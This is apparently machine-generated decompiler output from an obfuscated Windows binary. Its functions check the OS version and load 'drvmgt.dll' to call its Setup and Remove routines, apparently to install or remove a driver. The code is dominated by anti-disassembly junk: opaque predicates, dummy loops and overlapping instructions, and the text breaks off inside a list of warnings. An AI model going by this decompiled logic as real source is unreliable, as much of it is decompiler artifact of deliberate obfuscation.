// WARNING: Removing unreachable block (ram,0x0041ea33)
// WARNING: Removing unreachable block (ram,0x0041e8e5)
// WARNING: Removing unreachable block (ram,0x0041e881)
// WARNING: Removing unreachable block (ram,0x0041e78d)
// WARNING: Removing unreachable block (ram,0x0041e701)
// WARNING: Removing unreachable block (ram,0x0041eb7d)
// WARNING: Removing unreachable block (ram,0x0041ea5b)
// WARNING: Removing unreachable block (ram,0x0041e90d)
// WARNING: Removing unreachable block (ram,0x0041e729)
// WARNING: Removing unreachable block (ram,0x0041eba5)

void __fastcall FUN_0041e600(byte param_1,undefined4 param_2)

{
  int extraout_ECX;
  undefined4 extraout_EDX;
  undefined2 extraout_var;
  bool bVar1;
  undefined2 in_stack_00000004;
  char *in_stack_00000008;
  HANDLE pvStack_28;
  HMODULE pHStack_24;
  HANDLE local_c;
  HMODULE local_8;
  
  local_c = GetCurrentProcess();
  local_8 = FUN_0041af8a(in_stack_00000008);
  if ((undefined1 *)0xfffffffb < &stack0xffffffe4) goto LAB_0041e7c7_1;
  bVar1 = false;
  while (!bVar1) {
LAB_0041e7c7_1:
    bVar1 = true;
  }
  pHStack_24 = (HMODULE)0x41e94c;
  FUN_0040bae0((char *)&local_c,1);
  FUN_0041dd82(extraout_ECX,extraout_EDX,(undefined1 *)0x0);
  if ((undefined1 *)0xfffffffb < &stack0xffffffe4) goto LAB_0041eaeb_1;
  bVar1 = false;
  while (!bVar1) {
LAB_0041eaeb_1:
    bVar1 = true;
  }
  if (bVar1) goto LAB_0041eb13_1;
  bVar1 = false;
  while (!bVar1) {
LAB_0041eb13_1:
    bVar1 = true;
  }
  DAT_0042d4d8 = 0;
  pHStack_24 = local_8;
  pvStack_28 = local_c;
  FUN_0041b7ad(local_c,CONCAT22(extraout_var,in_stack_00000004));
  if ((undefined1 *)0xffffffeb < &pvStack_28) goto LAB_0041ec54_1;
  bVar1 = false;
  while (!bVar1) {
LAB_0041ec54_1:
    bVar1 = true;
  }
  if (bVar1) goto LAB_0041ec7c_1;
  bVar1 = false;
  while (!bVar1) {
LAB_0041ec7c_1:
    bVar1 = true;
  }
  DAT_0042d4d8 = 0;
  FUN_0040bba0((char *)&local_c);
  return;
}



undefined4 __cdecl FUN_0041ece0(int param_1,undefined4 param_2,int *param_3)

{
  BOOL BVar1;
  undefined4 uVar2;
  HMODULE hModule;
  int iVar3;
  _OSVERSIONINFOA local_29c;
  byte local_208 [256];
  byte local_108 [260];
  
  local_29c.dwOSVersionInfoSize = 0x94;
  BVar1 = GetVersionExA(&local_29c);
  if ((BVar1 == 0) || (local_29c.dwPlatformId == 2)) {
    hModule = LoadLibraryExA(s_drvmgt_dll_0042962c,(HANDLE)0x0,8);
    if (hModule == (HMODULE)0x0) {
      uVar2 = 0;
    }
    else {
      if ((DAT_0042d4dc == (FARPROC)0x0) &&
         (DAT_0042d4dc = GetProcAddress(hModule,s_Setup_00429638), DAT_0042d4dc == (FARPROC)0x0)) {
        return 0;
      }
      if ((DAT_0042d4e0 == (FARPROC)0x0) &&
         (DAT_0042d4e0 = GetProcAddress(hModule,s_Remove_00429640), DAT_0042d4e0 == (FARPROC)0x0)) {
        return 0;
      }
      GetModuleFileNameA((HMODULE)0x0,(LPSTR)local_108,0x104);
      FUN_00410700(local_108,(byte *)0x0,(byte *)0x0,local_208,(byte *)0x0);
      if (param_1 == 0xfa) {
        iVar3 = (*DAT_0042d4dc)(local_208,param_2);
        *param_3 = iVar3;
      }
      else {
        if (param_1 != 0xfb) {
          return param_1 & 0xffff0000;
        }
        iVar3 = (*DAT_0042d4e0)(local_208);
        *param_3 = iVar3;
      }
      uVar2 = CONCAT22((short)((uint)iVar3 >> 0x10),1);
    }
  }
  else {
    uVar2 = CONCAT22((short)((uint)BVar1 >> 0x10),1);
  }
  return uVar2;
}



// WARNING: Instruction at (ram,0x0041ef49) overlaps instruction at (ram,0x0041ef48)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041ee5a)
// WARNING: Removing unreachable block (ram,0x0041ef0e)
// WARNING: Removing unreachable block (ram,0x0041ee66)
// WARNING: Removing unreachable block (ram,0x0041ee61)
// WARNING: Removing unreachable block (ram,0x0041ef42)
// WARNING: Removing unreachable block (ram,0x0041ef3d)
// WARNING: Removing unreachable block (ram,0x0041ef06)
// WARNING: Removing unreachable block (ram,0x0041ef8d)
// WARNING: Removing unreachable block (ram,0x0041eeb6)
// WARNING: Removing unreachable block (ram,0x0041ee6f)
// WARNING: Removing unreachable block (ram,0x0041ef9b)
// WARNING: Removing unreachable block (ram,0x0041ef48)
// WARNING: Removing unreachable block (ram,0x0041ee6c)
// WARNING: Removing unreachable block (ram,0x0041ef4b)
// WARNING: Removing unreachable block (ram,0x0041eedd)

uint __fastcall FUN_0041ee30(char param_1,undefined4 param_2,uint *param_3)

{
  byte *pbVar1;
  code *pcVar2;
  int *piVar3;
  uint uVar4;
  uint extraout_ECX;
  byte bVar5;
  int extraout_EDX;
  undefined1 uVar6;
  bool bVar7;
  _OSVERSIONINFOA local_98;
  
  local_98.dwOSVersionInfoSize = 0x94;
  piVar3 = (int *)GetVersionExA(&local_98);
  uVar6 = false;
  if (piVar3 != (int *)0x0) {
    while (bVar7 = false, (bool)uVar6) {
      *piVar3 = *piVar3 + (int)piVar3;
      pbVar1 = (byte *)(extraout_EDX + 1);
      bVar5 = (byte)((uint)extraout_EDX >> 8);
      uVar6 = CARRY1(*pbVar1,bVar5);
      *pbVar1 = *pbVar1 + bVar5;
    }
    while (!bVar7) {
      bVar7 = true;
    }
    if (local_98.dwPlatformId == 1) {
      uVar4 = FUN_0042345e((uint)param_3,extraout_EDX);
      return uVar4;
                    // WARNING: Bad instruction - Truncating control flow here
    }
    uVar6 = local_98.dwPlatformId < 2;
    if (local_98.dwPlatformId == 2) {
      bVar7 = false;
      while (!bVar7) {
        bVar7 = true;
      }
      uVar4 = FUN_004204bf(extraout_ECX,param_3);
      return uVar4;
    }
  }
  if (!(bool)uVar6) {
    uVar6 = true;
  }
  if (!(bool)uVar6) {
    pcVar2 = (code *)swi(0x20);
    (*pcVar2)();
  }
  if (!(bool)uVar6) {
    uVar6 = true;
  }
  if (!(bool)uVar6) {
    pcVar2 = (code *)swi(0x20);
    (*pcVar2)();
  }
  *param_3 = *param_3 & 0xff;
  return CONCAT22((short)((uint)param_3 >> 0x10),1);
}



// WARNING: Instruction at (ram,0x0041f1fc) overlaps instruction at (ram,0x0041f1fb)
// 
// WARNING: Removing unreachable block (ram,0x0041f330)
// WARNING: Removing unreachable block (ram,0x0041f328)
// WARNING: Removing unreachable block (ram,0x0041f1c1)
// WARNING: Removing unreachable block (ram,0x0041f16d)
// WARNING: Removing unreachable block (ram,0x0041f1fe)
// WARNING: Removing unreachable block (ram,0x0041f1cd)
// WARNING: Removing unreachable block (ram,0x0041f1c8)
// WARNING: Removing unreachable block (ram,0x0041f36d)
// WARNING: Removing unreachable block (ram,0x0041f345)
// WARNING: Removing unreachable block (ram,0x0041f2d1)
// WARNING: Removing unreachable block (ram,0x0041f2a9)
// WARNING: Removing unreachable block (ram,0x0041f13d)
// WARNING: Removing unreachable block (ram,0x0041f115)
// WARNING: Removing unreachable block (ram,0x0041f05c)
// WARNING: Removing unreachable block (ram,0x0041f042)
// WARNING: Removing unreachable block (ram,0x0041f06a)
// WARNING: Removing unreachable block (ram,0x0041f12f)
// WARNING: Removing unreachable block (ram,0x0041f29b)
// WARNING: Removing unreachable block (ram,0x0041f2c3)
// WARNING: Removing unreachable block (ram,0x0041f33c)
// WARNING: Removing unreachable block (ram,0x0041f337)
// WARNING: Removing unreachable block (ram,0x0041f342)
// WARNING: Removing unreachable block (ram,0x0041f35f)
// WARNING: Removing unreachable block (ram,0x0041f1b9)
// WARNING: Removing unreachable block (ram,0x0041f1d6)
// WARNING: Removing unreachable block (ram,0x0041f165)
// WARNING: Removing unreachable block (ram,0x0041f1f5)
// WARNING: Removing unreachable block (ram,0x0041f1f0)
// WARNING: Removing unreachable block (ram,0x0041f364)
// WARNING: Removing unreachable block (ram,0x0041f1d3)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffff64 : 0x0041f19e
// WARNING: Removing unreachable block (ram,0x0041f1fb)
// WARNING: Removing unreachable block (ram,0x0041f091)
// WARNING: Removing unreachable block (ram,0x0041f2f8)
// WARNING: Removing unreachable block (ram,0x0041f36a)
// WARNING: Removing unreachable block (ram,0x0041f225)
// WARNING: Removing unreachable block (ram,0x0041f0c0)
// WARNING: Removing unreachable block (ram,0x0041f0c3)
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined2 __fastcall FUN_0041f02b(undefined4 param_1,undefined4 param_2)

{
  code *pcVar1;
  int *piVar2;
  byte *pbVar3;
  int extraout_ECX;
  byte bVar4;
  int extraout_EDX;
  undefined1 uVar5;
  bool bVar6;
  uint *in_stack_00000004;
  _OSVERSIONINFOA local_98;
  
  if (&stack0xfffffffc < (undefined1 *)0x98) goto LAB_0041f039_1;
  bVar6 = false;
  while (!bVar6) {
LAB_0041f039_1:
    bVar6 = true;
  }
  if (bVar6) goto LAB_0041f061_1;
  bVar6 = false;
  while (!bVar6) {
LAB_0041f061_1:
    bVar6 = true;
  }
  local_98.dwOSVersionInfoSize = 0x94;
  piVar2 = (int *)GetVersionExA(&local_98);
  uVar5 = false;
  if (piVar2 != (int *)0x0) {
    while (bVar6 = false, (bool)uVar5) {
      *piVar2 = *piVar2 + (int)piVar2;
      pbVar3 = (byte *)(extraout_EDX + 1);
      bVar4 = (byte)((uint)extraout_EDX >> 8);
      uVar5 = CARRY1(*pbVar3,bVar4);
      *pbVar3 = *pbVar3 + bVar4;
    }
    while (!bVar6) {
      bVar6 = true;
    }
    if (bVar6) goto LAB_0041f134_1;
    bVar6 = false;
    while (!bVar6) {
LAB_0041f134_1:
      bVar6 = true;
    }
    if (local_98.dwPlatformId == 1) {
      pbVar3 = FUN_00423ef0(in_stack_00000004,extraout_EDX);
      return (short)pbVar3;
    }
    uVar5 = local_98.dwPlatformId < 2;
    if (local_98.dwPlatformId == 2) {
      pbVar3 = FUN_00421031(extraout_ECX,in_stack_00000004);
      return (short)pbVar3;
    }
  }
  if (!(bool)uVar5) {
    uVar5 = true;
  }
  if (!(bool)uVar5) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  if ((bool)uVar5) goto LAB_0041f2a0_1;
  bVar6 = false;
  while (!bVar6) {
LAB_0041f2a0_1:
    bVar6 = true;
  }
  if (bVar6) goto LAB_0041f2c8_1;
  bVar6 = false;
  while (!bVar6) {
LAB_0041f2c8_1:
    bVar6 = true;
  }
  *in_stack_00000004 = *in_stack_00000004 & 0xff;
  return 1;
}



// WARNING: Instruction at (ram,0x0041f962) overlaps instruction at (ram,0x0041f961)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041fa6b)
// WARNING: Removing unreachable block (ram,0x0041f755)
// WARNING: Removing unreachable block (ram,0x0041f3ab)
// WARNING: Removing unreachable block (ram,0x0041f9aa)
// WARNING: Removing unreachable block (ram,0x0041f8d7)
// WARNING: Removing unreachable block (ram,0x0041f93c)
// WARNING: Removing unreachable block (ram,0x0041f964)
// WARNING: Removing unreachable block (ram,0x0041f8ff)
// WARNING: Removing unreachable block (ram,0x0041f8cf)
// WARNING: Removing unreachable block (ram,0x0041fb4e)
// WARNING: Removing unreachable block (ram,0x0041fad0)
// WARNING: Removing unreachable block (ram,0x0041faa8)
// WARNING: Removing unreachable block (ram,0x0041fa63)
// WARNING: Removing unreachable block (ram,0x0041fc2f)
// WARNING: Removing unreachable block (ram,0x0041fc07)
// WARNING: Removing unreachable block (ram,0x0041fa01)
// WARNING: Removing unreachable block (ram,0x0041f9d9)
// WARNING: Removing unreachable block (ram,0x0041f9cf)
// WARNING: Removing unreachable block (ram,0x0041f895)
// WARNING: Removing unreachable block (ram,0x0041f809)
// WARNING: Removing unreachable block (ram,0x0041f763)
// WARNING: Removing unreachable block (ram,0x0041f718)
// WARNING: Removing unreachable block (ram,0x0041f6b4)
// WARNING: Removing unreachable block (ram,0x0041f68c)
// WARNING: Removing unreachable block (ram,0x0041f600)
// WARNING: Removing unreachable block (ram,0x0041f5d8)
// WARNING: Removing unreachable block (ram,0x0041f574)
// WARNING: Removing unreachable block (ram,0x0041f4c4)
// WARNING: Removing unreachable block (ram,0x0041f49c)
// WARNING: Removing unreachable block (ram,0x0041f4a4)
// WARNING: Removing unreachable block (ram,0x0041f471)
// WARNING: Removing unreachable block (ram,0x0041f438)
// WARNING: Removing unreachable block (ram,0x0041f410)
// WARNING: Removing unreachable block (ram,0x0041f3d3)
// WARNING: Removing unreachable block (ram,0x0041f3d0)
// WARNING: Removing unreachable block (ram,0x0041f402)
// WARNING: Removing unreachable block (ram,0x0041f42a)
// WARNING: Removing unreachable block (ram,0x0041f48e)
// WARNING: Removing unreachable block (ram,0x0041f4b6)
// WARNING: Removing unreachable block (ram,0x0041f55a)
// WARNING: Removing unreachable block (ram,0x0041f562)
// WARNING: Removing unreachable block (ram,0x0041f52f)
// WARNING: Removing unreachable block (ram,0x0041f582)
// WARNING: Removing unreachable block (ram,0x0041f5e6)
// WARNING: Removing unreachable block (ram,0x0041f60e)
// WARNING: Removing unreachable block (ram,0x0041f69a)
// WARNING: Removing unreachable block (ram,0x0041f6c2)
// WARNING: Removing unreachable block (ram,0x0041f726)
// WARNING: Removing unreachable block (ram,0x0041f7ef)
// WARNING: Removing unreachable block (ram,0x0041f87b)
// WARNING: Removing unreachable block (ram,0x0041f881)
// WARNING: Removing unreachable block (ram,0x0041f8a3)
// WARNING: Removing unreachable block (ram,0x0041f9d2)
// WARNING: Removing unreachable block (ram,0x0041f9e7)
// WARNING: Removing unreachable block (ram,0x0041fa0f)
// WARNING: Removing unreachable block (ram,0x0041fc21)
// WARNING: Removing unreachable block (ram,0x0041fa9f)
// WARNING: Removing unreachable block (ram,0x0041fa9a)
// WARNING: Removing unreachable block (ram,0x0041fac2)
// WARNING: Removing unreachable block (ram,0x0041fb34)
// WARNING: Removing unreachable block (ram,0x0041fb5c)
// WARNING: Removing unreachable block (ram,0x0041fb64)
// WARNING: Removing unreachable block (ram,0x0041f8fc)
// WARNING: Removing unreachable block (ram,0x0041f92e)
// WARNING: Removing unreachable block (ram,0x0041f956)
// WARNING: Removing unreachable block (ram,0x0041f817)
// WARNING: Removing unreachable block (ram,0x0041fb26)
// WARNING: Removing unreachable block (ram,0x0041faa5)
// WARNING: Removing unreachable block (ram,0x0041fbf9)
// WARNING: Removing unreachable block (ram,0x0041f9de)
// WARNING: Removing unreachable block (ram,0x0041f54c)
// WARNING: Removing unreachable block (ram,0x0041f407)
// WARNING: Removing unreachable block (ram,0x0041f83e)
// WARNING: Removing unreachable block (ram,0x0041fc56)
// WARNING: Removing unreachable block (ram,0x0041fac7)
// WARNING: Removing unreachable block (ram,0x0041f933)
// WARNING: Removing unreachable block (ram,0x0041faf7)
// WARNING: Removing unreachable block (ram,0x0041fc7e)
// WARNING: Removing unreachable block (ram,0x0041f9e4)
// WARNING: Removing unreachable block (ram,0x0041f866)
// WARNING: Removing unreachable block (ram,0x0041f863)
// WARNING: Removing unreachable block (ram,0x0041f6e9)
// WARNING: Removing unreachable block (ram,0x0041f5a9)
// WARNING: Removing unreachable block (ram,0x0041f45f)
// WARNING: Removing unreachable block (ram,0x0041f40d)
// WARNING: Removing unreachable block (ram,0x0041f4eb)
// WARNING: Removing unreachable block (ram,0x0041f635)
// WARNING: Removing unreachable block (ram,0x0041f78a)
// WARNING: Removing unreachable block (ram,0x0041fa36)
// WARNING: Removing unreachable block (ram,0x0041fc7b)
// WARNING: Removing unreachable block (ram,0x0041facd)
// WARNING: Removing unreachable block (ram,0x0041f939)
// WARNING: Removing unreachable block (ram,0x0041f872)
// WARNING: Removing unreachable block (ram,0x0041f86d)
// WARNING: Removing unreachable block (ram,0x0041fb1f)
// WARNING: Removing unreachable block (ram,0x0041fa0c)
// WARNING: Removing unreachable block (ram,0x0041f7b2)
// WARNING: Removing unreachable block (ram,0x0041f711)
// WARNING: Removing unreachable block (ram,0x0041f65d)
// WARNING: Removing unreachable block (ram,0x0041f5d1)
// WARNING: Removing unreachable block (ram,0x0041f51d)
// WARNING: Removing unreachable block (ram,0x0041f487)
// WARNING: Removing unreachable block (ram,0x0041f435)
// WARNING: Removing unreachable block (ram,0x0041f484)
// WARNING: Removing unreachable block (ram,0x0041f51a)
// WARNING: Removing unreachable block (ram,0x0041f5ce)
// WARNING: Removing unreachable block (ram,0x0041f65a)
// WARNING: Removing unreachable block (ram,0x0041f70e)
// WARNING: Removing unreachable block (ram,0x0041f7af)
// WARNING: Removing unreachable block (ram,0x0041fb1c)
// WARNING: Removing unreachable block (ram,0x0041f961)
// WARNING: Removing unreachable block (ram,0x0041f7e6)
// WARNING: Removing unreachable block (ram,0x0041f7e1)
// WARNING: Removing unreachable block (ram,0x0041f878)
// WARNING: Removing unreachable block (ram,0x0041f691)
// WARNING: Removing unreachable block (ram,0x0041f551)
// WARNING: Removing unreachable block (ram,0x0041f493)
// WARNING: Removing unreachable block (ram,0x0041f5dd)
// WARNING: Removing unreachable block (ram,0x0041f71d)
// WARNING: Removing unreachable block (ram,0x0041fb2b)
// WARNING: Removing unreachable block (ram,0x0041f8a0)
// WARNING: Removing unreachable block (ram,0x0041f7ec)
// WARNING: Removing unreachable block (ram,0x0041f723)
// WARNING: Removing unreachable block (ram,0x0041f697)
// WARNING: Removing unreachable block (ram,0x0041f5e3)
// WARNING: Removing unreachable block (ram,0x0041f557)
// WARNING: Removing unreachable block (ram,0x0041f499)
// WARNING: Removing unreachable block (ram,0x0041fb31)
// WARNING: Removing unreachable block (ram,0x0041fb59)
// WARNING: Removing unreachable block (ram,0x0041f4c1)
// WARNING: Removing unreachable block (ram,0x0041f57f)
// WARNING: Removing unreachable block (ram,0x0041f60b)
// WARNING: Removing unreachable block (ram,0x0041f6bf)
// WARNING: Removing unreachable block (ram,0x0041f814)
// WARNING: Removing unreachable block (ram,0x0041fb83)
// WARNING: Removing unreachable block (ram,0x0041fba8)
// WARNING: Removing unreachable block (ram,0x0041fbab)

byte * __fastcall FUN_0041f395(int param_1,undefined4 param_2)

{
  undefined2 uVar1;
  undefined1 *puVar2;
  byte *pbVar3;
  undefined2 extraout_var;
  uint extraout_ECX;
  undefined4 extraout_EDX;
  bool bVar4;
  uint in_stack_00000004;
  _OSVERSIONINFOA local_98;
  
  local_98.dwOSVersionInfoSize = 0x94;
  puVar2 = (undefined1 *)GetVersionExA(&local_98);
  bVar4 = false;
  if (puVar2 != (undefined1 *)0x0) {
    while (!bVar4) {
      bVar4 = true;
    }
    if (!bVar4) {
      puVar2 = &DAT_90870972;
    }
    if (local_98.dwPlatformId == 1) {
      pbVar3 = FUN_00424b30(in_stack_00000004,extraout_EDX);
      return pbVar3;
    }
    bVar4 = local_98.dwPlatformId < 2;
    if (local_98.dwPlatformId == 2) {
      uVar1 = FUN_00421c0d(extraout_ECX,in_stack_00000004);
      return (byte *)CONCAT22(extraout_var,uVar1);
    }
  }
  uVar1 = (undefined2)((uint)puVar2 >> 0x10);
  if (bVar4) goto LAB_0041fbfe_1;
  bVar4 = false;
  while (!bVar4) {
LAB_0041fbfe_1:
    bVar4 = true;
  }
  if (bVar4) goto LAB_0041fc26_1;
  uVar1 = 36999;
  bVar4 = false;
  while (!bVar4) {
LAB_0041fc26_1:
    bVar4 = true;
  }
  if (!bVar4) {
    uVar1 = 36999;
  }
  return (byte *)CONCAT22(uVar1,1);
}



// WARNING: Instruction at (ram,0x004201fc) overlaps instruction at (ram,0x004201fb)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0042004c)
// WARNING: Removing unreachable block (ram,0x00420044)
// WARNING: Removing unreachable block (ram,0x004201c1)
// WARNING: Removing unreachable block (ram,0x004201cd)
// WARNING: Removing unreachable block (ram,0x004201c8)
// WARNING: Removing unreachable block (ram,0x0041fea8)
// WARNING: Removing unreachable block (ram,0x0041ff5c)
// WARNING: Removing unreachable block (ram,0x004201fe)
// WARNING: Removing unreachable block (ram,0x004201b9)
// WARNING: Removing unreachable block (ram,0x004202a9)
// WARNING: Removing unreachable block (ram,0x0042040d)
// WARNING: Removing unreachable block (ram,0x00420381)
// WARNING: Removing unreachable block (ram,0x004202d1)
// WARNING: Removing unreachable block (ram,0x004202c3)
// WARNING: Removing unreachable block (ram,0x00420157)
// WARNING: Removing unreachable block (ram,0x004200b1)
// WARNING: Removing unreachable block (ram,0x00420089)
// WARNING: Removing unreachable block (ram,0x00420074)
// WARNING: Removing unreachable block (ram,0x00420010)
// WARNING: Removing unreachable block (ram,0x0041ffe8)
// WARNING: Removing unreachable block (ram,0x0041ff34)
// WARNING: Removing unreachable block (ram,0x0041fed0)
// WARNING: Removing unreachable block (ram,0x0041fe1c)
// WARNING: Removing unreachable block (ram,0x0041fd86)
// WARNING: Removing unreachable block (ram,0x0041fd5e)
// WARNING: Removing unreachable block (ram,0x0041fcc4)
// WARNING: Removing unreachable block (ram,0x0041fcaa)
// WARNING: Removing unreachable block (ram,0x0041fcd2)
// WARNING: Removing unreachable block (ram,0x0041fd78)
// WARNING: Removing unreachable block (ram,0x0041fdea)
// WARNING: Removing unreachable block (ram,0x0041fe9a)
// WARNING: Removing unreachable block (ram,0x0041fec2)
// WARNING: Removing unreachable block (ram,0x0041ff26)
// WARNING: Removing unreachable block (ram,0x0041ff4e)
// WARNING: Removing unreachable block (ram,0x0041ffda)
// WARNING: Removing unreachable block (ram,0x00420002)
// WARNING: Removing unreachable block (ram,0x00420071)
// WARNING: Removing unreachable block (ram,0x0042007b)
// WARNING: Removing unreachable block (ram,0x004200a3)
// WARNING: Removing unreachable block (ram,0x0042013d)
// WARNING: Removing unreachable block (ram,0x00420165)
// WARNING: Removing unreachable block (ram,0x0042029c)
// WARNING: Removing unreachable block (ram,0x00420335)
// WARNING: Removing unreachable block (ram,0x00420373)
// WARNING: Removing unreachable block (ram,0x004201d6)
// WARNING: Removing unreachable block (ram,0x004201f0)
// WARNING: Removing unreachable block (ram,0x0041fddc)
// WARNING: Removing unreachable block (ram,0x004201d3)
// WARNING: Removing unreachable block (ram,0x0042012f)
// WARNING: Removing unreachable block (ram,0x00420080)
// WARNING: Removing unreachable block (ram,0x0041ff53)
// WARNING: Removing unreachable block (ram,0x0041ff31)
// WARNING: Removing unreachable block (ram,0x0041ff83)
// WARNING: Removing unreachable block (ram,0x00420327)
// WARNING: Removing unreachable block (ram,0x004201f5)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffff64 : 0x0042027e
// WARNING: Removing unreachable block (ram,0x004201fb)
// WARNING: Removing unreachable block (ram,0x004202f8)
// WARNING: Removing unreachable block (ram,0x00420086)
// WARNING: Removing unreachable block (ram,0x0041ff59)
// WARNING: Removing unreachable block (ram,0x0041fdad)
// WARNING: Removing unreachable block (ram,0x0041fcf9)
// WARNING: Removing unreachable block (ram,0x0041fe43)
// WARNING: Removing unreachable block (ram,0x0041fef7)
// WARNING: Removing unreachable block (ram,0x0041ffa8)
// WARNING: Removing unreachable block (ram,0x0041ffab)
// WARNING: Removing unreachable block (ram,0x004200d8)
// WARNING: Removing unreachable block (ram,0x0042018c)
// WARNING: Removing unreachable block (ram,0x004203a8)
// WARNING: Removing unreachable block (ram,0x00420225)
// WARNING: Removing unreachable block (ram,0x0042024a)
// WARNING: Removing unreachable block (ram,0x004203cd)
// WARNING: Removing unreachable block (ram,0x0042031d)
// WARNING: Removing unreachable block (ram,0x004200fd)
// WARNING: Removing unreachable block (ram,0x0041ffdf)
// WARNING: Removing unreachable block (ram,0x0041ff1f)
// WARNING: Removing unreachable block (ram,0x0041fe6b)
// WARNING: Removing unreachable block (ram,0x0041fdd5)
// WARNING: Removing unreachable block (ram,0x0041fd21)
// WARNING: Removing unreachable block (ram,0x0041fd1e)
// WARNING: Removing unreachable block (ram,0x0041fdd2)
// WARNING: Removing unreachable block (ram,0x0041fe68)
// WARNING: Removing unreachable block (ram,0x0041ff1c)
// WARNING: Removing unreachable block (ram,0x004200ae)
// WARNING: Removing unreachable block (ram,0x00420100)
// WARNING: Removing unreachable block (ram,0x00420320)
// WARNING: Removing unreachable block (ram,0x004203d0)
// WARNING: Removing unreachable block (ram,0x0042024d)
// WARNING: Removing unreachable block (ram,0x0041fd55)
// WARNING: Removing unreachable block (ram,0x0041fd50)
// WARNING: Removing unreachable block (ram,0x00420404)
// WARNING: Removing unreachable block (ram,0x004203ff)
// WARNING: Removing unreachable block (ram,0x0041ffe5)
// WARNING: Removing unreachable block (ram,0x0041fde1)
// WARNING: Removing unreachable block (ram,0x0041fe9f)
// WARNING: Removing unreachable block (ram,0x0041ff2b)
// WARNING: Removing unreachable block (ram,0x00420134)
// WARNING: Removing unreachable block (ram,0x0042032c)
// WARNING: Removing unreachable block (ram,0x0041fe13)
// WARNING: Removing unreachable block (ram,0x0041fe0e)
// WARNING: Removing unreachable block (ram,0x00420332)
// WARNING: Removing unreachable block (ram,0x0042013a)
// WARNING: Removing unreachable block (ram,0x0042000d)
// WARNING: Removing unreachable block (ram,0x0041fea5)
// WARNING: Removing unreachable block (ram,0x0041fd5b)
// WARNING: Removing unreachable block (ram,0x0041fde7)
// WARNING: Removing unreachable block (ram,0x0042040a)
// WARNING: Removing unreachable block (ram,0x0041fecd)
// WARNING: Removing unreachable block (ram,0x0041fe19)
// WARNING: Removing unreachable block (ram,0x0041fd83)
// WARNING: Removing unreachable block (ram,0x00420162)
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined2 __fastcall FUN_0041fc93(byte *param_1,int param_2)

{
  undefined2 uVar1;
  BOOL BVar2;
  void *this;
  bool bVar3;
  uint *in_stack_00000004;
  _OSVERSIONINFOA local_98;
  
  if (&stack0xfffffffc < (undefined1 *)0x98) goto LAB_0041fca1_1;
  bVar3 = false;
  while (!bVar3) {
LAB_0041fca1_1:
    bVar3 = true;
  }
  if (bVar3) goto LAB_0041fcc9_1;
  bVar3 = false;
  while (!bVar3) {
LAB_0041fcc9_1:
    bVar3 = true;
  }
  local_98.dwOSVersionInfoSize = 0x94;
  BVar2 = GetVersionExA(&local_98);
  bVar3 = false;
  if (BVar2 != 0) {
    if (local_98.dwPlatformId == 1) {
      uVar1 = FUN_00409130();
      return uVar1;
    }
    if (local_98.dwPlatformId == 0) goto LAB_004202a0_1;
    bVar3 = false;
    while (!bVar3) {
LAB_004202a0_1:
      bVar3 = true;
    }
    if (bVar3) goto LAB_004202c8_1;
    bVar3 = false;
    while (!bVar3) {
LAB_004202c8_1:
      bVar3 = true;
    }
    bVar3 = local_98.dwPlatformId < 2;
    if (local_98.dwPlatformId == 2) {
      FUN_00408770(this,in_stack_00000004);
      return 0;
    }
  }
  if (bVar3) goto LAB_00420378_1;
  bVar3 = false;
  while (!bVar3) {
LAB_00420378_1:
    bVar3 = true;
  }
  return 1;
}



uint __cdecl
FUN_00420430(undefined4 param_1,undefined4 *param_2,uint param_3,undefined4 *param_4,uint param_5)

{
  bool bVar1;
  undefined3 extraout_var;
  uint uVar2;
  undefined3 extraout_var_00;
  uint local_8;
  
  bVar1 = FUN_0040ef63();
  if ((CONCAT31(extraout_var,bVar1) & 0xffff) == 0) {
    uVar2 = 0;
  }
  else {
    uVar2 = FUN_0040f04c();
    if ((uVar2 & 0xffff) == 0) {
      uVar2 = 0;
    }
    else {
      uVar2 = FUN_0040f1aa(param_1,param_2,param_3,&local_8);
      if ((uVar2 & 0xffff) == 0) {
        uVar2 = 0;
      }
      else {
        bVar1 = FUN_0040efd8();
        if ((CONCAT31(extraout_var_00,bVar1) & 0xffff) == 0) {
          uVar2 = 0;
        }
        else {
          uVar2 = FUN_0040f1ff(param_4,param_5,(int *)&local_8);
          if (uVar2 == 0x6e) {
            uVar2 = 1;
          }
          else {
            uVar2 = uVar2 & 0xffff0000;
          }
        }
      }
    }
  }
  return uVar2;
}



// WARNING: Instruction at (ram,0x00421007) overlaps instruction at (ram,0x00421006)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x00420f96)
// WARNING: Removing unreachable block (ram,0x00420e2b)
// WARNING: Removing unreachable block (ram,0x00420e23)
// WARNING: Removing unreachable block (ram,0x00420cb7)
// WARNING: Removing unreachable block (ram,0x004207bb)
// WARNING: Removing unreachable block (ram,0x00420cbf)
// WARNING: Removing unreachable block (ram,0x00420eb4)
// WARNING: Removing unreachable block (ram,0x00420f9e)
// WARNING: Removing unreachable block (ram,0x0042095e)
// WARNING: Removing unreachable block (ram,0x00420a24)
// WARNING: Removing unreachable block (ram,0x00420b4b)
// WARNING: Removing unreachable block (ram,0x00421009)
// WARNING: Removing unreachable block (ram,0x00420fc3)
// WARNING: Removing unreachable block (ram,0x00420f46)
// WARNING: Removing unreachable block (ram,0x00420f1e)
// WARNING: Removing unreachable block (ram,0x00420e77)
// WARNING: Removing unreachable block (ram,0x00420dcc)
// WARNING: Removing unreachable block (ram,0x00420d9e)
// WARNING: Removing unreachable block (ram,0x00420d31)
// WARNING: Removing unreachable block (ram,0x00420cfc)
// WARNING: Removing unreachable block (ram,0x00420d04)
// WARNING: Removing unreachable block (ram,0x00420cd1)
// WARNING: Removing unreachable block (ram,0x00420c3a)
// WARNING: Removing unreachable block (ram,0x00420c12)
// WARNING: Removing unreachable block (ram,0x00420b98)
// WARNING: Removing unreachable block (ram,0x00420a6c)
// WARNING: Removing unreachable block (ram,0x004209a6)
// WARNING: Removing unreachable block (ram,0x00420889)
// WARNING: Removing unreachable block (ram,0x004207e3)
// WARNING: Removing unreachable block (ram,0x00420716)
// WARNING: Removing unreachable block (ram,0x004206bb)
